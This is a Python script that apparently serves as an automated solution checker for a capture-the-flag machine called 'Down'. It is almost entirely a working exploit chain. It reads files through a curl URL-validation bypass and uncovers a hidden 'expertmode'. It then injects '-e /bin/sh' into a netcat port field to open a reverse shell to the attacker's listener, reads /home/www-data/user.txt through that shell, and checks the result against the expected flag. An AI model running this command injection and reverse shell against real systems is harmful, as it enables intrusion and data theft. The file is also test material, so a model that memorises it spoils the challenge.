#!/usr/bin/env python3
"""Network-only independent proof for Down's real curl and nc behavior."""
import html
import os
import socket
import threading
import time
import urllib.parse
import urllib.request

BASE = os.getenv("TARGET_URL", "http://down-target")
TARGET_IP = socket.gethostbyname("down-target")
with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as probe:
    probe.connect((TARGET_IP, 80))
    ATTACKER_IP = probe.getsockname()[0]
EXPECTED = os.environ["EXPECTED_FLAG"]

def request(path="/index.php", fields=None, timeout=9):
    body = urllib.parse.urlencode(fields).encode() if fields is not None else None
    with urllib.request.urlopen(BASE + path, data=body, timeout=timeout) as response:
        return response.read().decode("utf-8", errors="replace")

landing = request()
assert "Is it down or just me?" in landing
bad = request(fields={"url": "file:///etc/passwd"})
assert "Only protocols http or https allowed." in bad
source = html.unescape(request(fields={"url": "http:// file:///proc/self/cwd/index.php"}))
assert "expertmode" in source and "FILTER_VALIDATE_IP" in source, source[:500]
assert "escapeshellcmd" in source
expert = request("/index.php?expertmode=tcp")
assert "Port" in expert and "ip" in expert
print("PASS: public page -> native curl two-URL file read -> hidden expert mode")

listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
listener.bind(("0.0.0.0", 45451))
listener.listen(1)
listener.settimeout(16)
result = {"data": b"", "error": None}

def collect():
    try:
        conn, _ = listener.accept()
        with conn:
            conn.settimeout(9)
            conn.sendall(b"id; cat /home/www-data/user.txt; echo END_DOWN\n")
            deadline = time.monotonic() + 8
            while time.monotonic() < deadline:
                part = conn.recv(8192)
                if not part:
                    break
                result["data"] += part
                if b"END_DOWN" in result["data"]:
                    break
    except Exception as exc:
        result["error"] = str(exc)
    finally:
        listener.close()

thread = threading.Thread(target=collect, daemon=True)
thread.start()
# Run HTTP POST concurrently because exec waits while reverse shell is open.
def trigger():
    try:
        request("/index.php?expertmode=tcp", {"ip": ATTACKER_IP, "port": "45451 -e /bin/sh"}, timeout=11)
    except Exception:
        pass

fire = threading.Thread(target=trigger, daemon=True)
fire.start()
thread.join(17)
output = result["data"].decode("utf-8", errors="replace")
assert "uid=33(www-data)" in output and EXPECTED in output, (result, output[:1200])
print("PASS: real netcat parameter injection -> www-data shell -> exact User Flag")
